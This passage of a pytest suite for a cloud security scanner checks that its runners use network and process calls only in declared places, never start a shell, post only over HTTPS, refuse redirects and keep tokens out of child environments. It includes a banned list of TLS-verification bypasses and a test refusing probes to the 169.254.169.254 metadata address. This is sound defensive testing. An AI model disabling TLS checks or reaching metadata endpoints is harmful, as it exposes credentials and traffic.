        out = srv.handle({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                          "params": {"name": tool, "arguments": args}})
        body = json.loads(out["result"]["content"][0]["text"])
        assert body.pop("_notice") == cnapp_mcp.DATA_NOTICE
        for own in ("note", "coverage_note", "scanned_at_note"):
            body.pop(own, None)
        served.append(json.dumps(body))
    assert json.loads(served[0])["returned"] == len(raw["results"])
    blob = "\n".join(served)
    for name in sorted(names):
        word = re.compile(r"(?<![A-Za-z0-9_\-])" + re.escape(name) + r"(?![A-Za-z0-9_\-])",
                          re.IGNORECASE)
        assert not word.search(blob), f"{name!r} reached the client with redaction on"


def test_g4_the_server_writes_diagnostics_to_stderr_only():
    """The MCP spec: "The server MUST NOT write anything to its stdout that is not a
    valid MCP message." A print() added for debugging would break every client, and
    silently — the client just sees a parse error."""
    tree = _tree(_MCP)
    for node in ast.walk(tree):
        if isinstance(node, ast.Call) and isinstance(node.func, ast.Name) \
                and node.func.id == "print":
            pytest.fail("cnapp_mcp.py calls print() — stdout carries MCP messages only; "
                        "use _log() which writes to stderr")
        if isinstance(node, ast.Attribute) and node.attr in ("stdout",) \
                and isinstance(node.value, ast.Name) and node.value.id == "sys":
            pass    # sys.stdout is legitimately the transport; print() is not


# ── H. Plane B: the customer-side scan runner ────────────────────────────────
# The overwatch-scan runner (deploy/scan-runner, engine/cnapp_scan_runner.py) must do two
# things nothing else in the product does: start processes (the pinned engines) and POST
# to a host it was given (the operator's hub). Section B lets it hold those primitives,
# and this section holds it to them: each primitive only inside the one function declared
# for it, engines started from argument lists and never a shell, the hub token and salt
# kept out of every engine's environment, HTTPS only with no redirect followed, and no
# module the hub runs importing it, because the plan's rule for Plane B is that the hub
# gains no egress. The behavioural proofs (a loopback HTTPS hub, a refused http:// URL, a
# redirect not followed, a token absent from every log) are in tests/test_scan_runner.py.
#
# overwatchctl (engine/cnapp_ctl.py, P10.2) is the second Plane B process: the operator's
# CLI over their own hub's API. It holds ONE primitive, the request, and no process
# primitive at all; its behavioural proofs are in tests/test_ctl.py.
_PLANE_B_FUNCS = {"cnapp_scan_runner.py": {"subprocess": "_default_exec",
                                           "urllib.request": "_default_post",
                                           "ssl": "_default_post"},
                  "cnapp_ctl.py": {"urllib.request": "_default_request",
                                   "ssl": "_default_request"},
                  # P2.4: the in-cluster runner. No subprocess at all; the Kubernetes API is
                  # read through aws_kube's GET-only transport, which it imports, not holds.
                  "cnapp_cluster_runner.py": {
                      "socket": "_default_tls_probe",
                      "http.client": "_default_http_get",
                      "urllib.request": "_default_post",
                      "ssl": ("_default_tls_probe", "_default_http_get", "_default_post")}}


def _plane_b_path(name):
    return module_path(name)


def _enclosing_function(tree, line):
    """The MODULE-LEVEL function a line sits in (a class or function nested inside it
    belongs to it), or None at module level, where no primitive is admitted at all."""
    for n in tree.body:
        if isinstance(n, (ast.FunctionDef, ast.AsyncFunctionDef)) and \
                n.lineno <= line <= n.end_lineno:
            return n.name
    return None


def test_h1_plane_b_is_pinned_and_swept():
    assert set(PLANE_B_PROCESSES) == {"cnapp_scan_runner.py", "cnapp_ctl.py",
                                      "cnapp_cluster_runner.py"}, (
        "the Plane B process list changed. Growing it is a decision: record it in NETWORK.md "
        "(Plane B) and docs/ACCUKNOX_PARITY_PLAN.md before widening it here.")
    assert set(PLANE_B_PROCESSES) == set(_PLANE_B_FUNCS)
    swept = {os.path.basename(f) for f in _app_modules()}
    for name in PLANE_B_PROCESSES:
        assert name in swept, (f"{name} is no longer in the shipped tree the tripwire reads; "
                               f"moving it under deploy/ would take it out of every sweep")
        assert name not in EGRESS_ALLOWLIST


def test_h2_each_primitive_lives_only_in_its_declared_function():
    for name, allowed in _PLANE_B_FUNCS.items():
        src = _src(_plane_b_path(name))
        tree = ast.parse(src)
        found = network_primitives_in(src)
        assert found, f"{name}: no primitive found, so this check would pass vacuously"
        seen_in = set()
        for line, what in found:
            root = next((p for p in allowed if what == p or what.startswith(p + ".")), None)
            assert root is not None, f"{name}:{line} reaches {what}, which Plane B does not admit"
            fn = _enclosing_function(tree, line)
            homes = _homes(allowed[root])
            assert fn in homes, (
                f"{name}:{line} reaches {what} in {fn!r}; it is admitted only in "
                f"{sorted(homes)!r}")
            seen_in.add(fn)
        assert seen_in == {f for v in allowed.values() for f in _homes(v)}


def _homes(v):
    """A primitive's declared function, or functions (the cluster runner holds ssl in three:
    its TLS probe, its AI GET over an HTTPS port, and its POST to the hub)."""
    return {v} if isinstance(v, str) else set(v)


def test_h3_engines_start_from_argument_lists_never_a_shell():
    src = _src(_plane_b_path("cnapp_scan_runner.py"))
    tree = ast.parse(src)
    aliases = _module_aliases(tree)
    for n in ast.walk(tree):                       # the function-local import counts too
        if isinstance(n, ast.Import):
            for a in n.names:
                aliases.setdefault(a.asname or a.name.split(".")[0], a.name.split(".")[0])
    calls = [n for n in ast.walk(tree) if isinstance(n, ast.Call)
             and (_dotted(n.func, aliases) or "").startswith("subprocess.")]
    assert [_dotted(c.func, aliases) for c in calls] == ["subprocess.run"], (
        "the runner starts processes in exactly one place, with subprocess.run")
    for c in calls:
        shell = next((k.value for k in c.keywords if k.arg == "shell"), None)
        assert isinstance(shell, ast.Constant) and shell.value is False, (
            "subprocess.run must say shell=False explicitly")
        assert c.args and not isinstance(c.args[0], (ast.Constant, ast.JoinedStr, ast.BinOp)), (
            "the command must be an argument list, never a string")
    assert shell_outs_in(src) == []


def test_h4_nothing_the_hub_runs_imports_a_plane_b_process():
    stems = {n[:-3] for n in PLANE_B_PROCESSES}
    offenders = {}
    for f in _app_modules():
        if os.path.basename(f) in PLANE_B_PROCESSES:
            continue
        for node in ast.walk(_tree(f)):
            hit = [m for m in _imported_modules(node) if m.split(".")[-1] in stems]
            if isinstance(node, ast.ImportFrom):
                hit += [a.name for a in node.names if a.name in stems]
            if hit:
                offenders.setdefault(os.path.relpath(f, ROOT), []).extend(hit)
    assert offenders == {}, (
        f"{offenders} import a Plane B process. The hub gains no egress (plan §4): the "
        f"runner reaches the hub through the ingest route, never through an import")


def test_h5_engines_never_receive_the_hub_token_or_the_salt():
    from engine import cnapp_scan_runner as R
    env = R.engine_env({"OW_TOKEN": "t0k3n-value", "OW_SECRET_SALT": "s4lt", "PATH": "/bin"})
    assert "OW_TOKEN" not in env and "OW_SECRET_SALT" not in env
    assert "t0k3n-value" not in repr(env) and "s4lt" not in repr(env)


def test_h6_posting_is_https_only_and_never_follows_a_redirect():
    from engine import cnapp_scan_runner as R
    with pytest.raises(R.PostRefused):
        R._default_post("http://127.0.0.1:9/api", b"{}", {}, timeout=1, cafile=None)
    with pytest.raises(R.PostRefused):
        R.validate_hub("http://hub.overwatch.local", "123456789012", None, "x" * 20)
    tree = ast.parse(_src(_plane_b_path("cnapp_scan_runner.py")))
    post = next(n for n in ast.walk(tree) if isinstance(n, ast.FunctionDef)
                and n.name == "_default_post")
    handlers = [c for c in ast.walk(post) if isinstance(c, ast.ClassDef)
                and any("HTTPRedirectHandler" in ast.unparse(b) for b in c.bases)]
    assert handlers, "_default_post must install its own redirect handler"
    meth = next(m for m in handlers[0].body if isinstance(m, ast.FunctionDef)
                and m.name == "redirect_request")
    rets = [r for r in ast.walk(meth) if isinstance(r, ast.Return)]
    assert rets and all(isinstance(r.value, ast.Constant) and r.value.value is None
                        for r in rets), "redirect_request must refuse every redirect"


def test_h7_the_cli_reaches_only_https_never_follows_a_redirect_and_starts_nothing():
    """overwatchctl: one request function, HTTPS only, its own redirect handler that
    refuses every redirect, TLS verification never switched off, no process started."""
    from engine import cnapp_ctl as C
    with pytest.raises(C.TransportError):
        C._default_request("GET", "http://127.0.0.1:9/api/accounts", {}, None, cafile=None,
                           client_cert=None, timeout=1, max_time=1, max_bytes=1)
    with pytest.raises(C.CtlError):
        C.validate_hub_url("http://hub.overwatch.local")
    src = _src(_plane_b_path("cnapp_ctl.py"))
    tree = ast.parse(src)
    req = next(n for n in tree.body if isinstance(n, ast.FunctionDef)
               and n.name == "_default_request")
    handlers = [c for c in ast.walk(req) if isinstance(c, ast.ClassDef)
                and any("HTTPRedirectHandler" in ast.unparse(b) for b in c.bases)]
    assert handlers, "_default_request must install its own redirect handler"
    meth = next(m for m in handlers[0].body if isinstance(m, ast.FunctionDef)
                and m.name == "redirect_request")
    rets = [r for r in ast.walk(meth) if isinstance(r, ast.Return)]
    assert rets and all(isinstance(r.value, ast.Constant) and r.value.value is None
                        for r in rets), "redirect_request must refuse every redirect"
    # verification is never relaxed: no CERT_NONE, no check_hostname = False, no
    # _create_unverified_context, anywhere in the file
    for banned in ("CERT_NONE", "check_hostname", "_create_unverified_context",
                   "verify_mode"):
        assert banned not in src, f"cnapp_ctl must not touch {banned}"
    assert not shell_outs_in(src)


# ── H, the in-cluster runner (P2.4/P5.7) ─────────────────────────────────────
# It holds three primitives (H2 pins where). These hold what each may do with them: the hub
# POST is HTTPS only and follows no redirect; the TLS probe sends a handshake and never
# application data; the AI probe sends only GETs, to the documented paths, with no body; and
# no probe reaches an address the cluster did not assign. Behavioural proofs (a loopback
# TLS server, a recording HTTP server) are in tests/test_cluster_runner.py.
def _cluster_runner_fn(name):
    tree = ast.parse(_src(_plane_b_path("cnapp_cluster_runner.py")))
    return tree, next(n for n in tree.body if isinstance(n, ast.FunctionDef) and n.name == name)


def test_h8_the_cluster_runner_posts_https_only_and_never_follows_a_redirect():
    from engine import cnapp_cluster_runner as R
    with pytest.raises(R.PostRefused):
        R._default_post("http://127.0.0.1:9/api", b"{}", {}, timeout=1, cafile=None)
    with pytest.raises(R.PostRefused):
        R.validate_hub("http://hub.overwatch.local", "k8s.cluster.x")
    _tree, post = _cluster_runner_fn("_default_post")
    handlers = [c for c in ast.walk(post) if isinstance(c, ast.ClassDef)
                and any("HTTPRedirectHandler" in ast.unparse(b) for b in c.bases)]
    meth = next(m for m in handlers[0].body if isinstance(m, ast.FunctionDef)
                and m.name == "redirect_request")
    rets = [r for r in ast.walk(meth) if isinstance(r, ast.Return)]
    assert rets and all(isinstance(r.value, ast.Constant) and r.value.value is None
                        for r in rets), "redirect_request must refuse every redirect"


def test_h9_the_tls_probe_sends_a_handshake_and_never_application_data():
    _tree, fn = _cluster_runner_fn("_default_tls_probe")
    writes = [c for c in ast.walk(fn) if isinstance(c, ast.Call)
              and isinstance(c.func, ast.Attribute) and c.func.attr in ("write", "send",
                                                                         "sendall", "sendto")]
    for c in writes:
        what = ast.unparse(c)
        assert what in ("incoming.write(data)", "sock.sendall(pending)"), (
            f"the TLS probe sends something other than handshake records: {what}")


def test_h10_the_ai_probe_sends_only_gets_to_documented_paths():
    tree, fn = _cluster_runner_fn("_default_http_get")
    reqs = [c for c in ast.walk(fn) if isinstance(c, ast.Call)
            and isinstance(c.func, ast.Attribute) and c.func.attr == "request"]
    assert reqs and all(isinstance(r.args[0], ast.Constant) and r.args[0].value == "GET"
                        and len(r.args) == 2 and not any(k.arg == "body" for k in r.keywords)
                        for r in reqs), "the AI probe sends a GET with no body, and nothing else"
    calls = [c for c in ast.walk(tree) if isinstance(c, ast.Call)
             and isinstance(c.func, ast.Name) and c.func.id == "http_get"]
    assert calls, "the AI probe is no longer reached through its http_get seam"
    for c in calls:
        assert ast.unparse(c.args[2]) in ("server.version_path", "server.list_path"), (
            f"an AI GET to a path that is not a documented one: {ast.unparse(c)}")


def test_h11_no_probe_reaches_an_address_the_cluster_did_not_assign():
    from engine import cnapp_cluster_runner as R
    from engine import k8s_probe
    seen = []
    t = k8s_probe.Target("ns", "svc", 443, "https", "169.254.169.254", "cluster-ip")
    out = R.probe_target(t, tls_probe=lambda *a, **k: seen.append(a) or {"state": "tls"})
    assert out["state"] == "not_probed" and seen == []
    cand = {"kind": "ollama", "namespace": "ai", "pod": "p", "reach": [
        {"address": "127.0.0.1", "port": 11434, "via": "pod-ip", "service": ""}]}
    out = R.probe_ai(cand, namespace="overwatch",
                     http_get=lambda *a, **k: seen.append(a) or (200, b"{}", ""))
    assert seen == [] and out["reachable"] is False
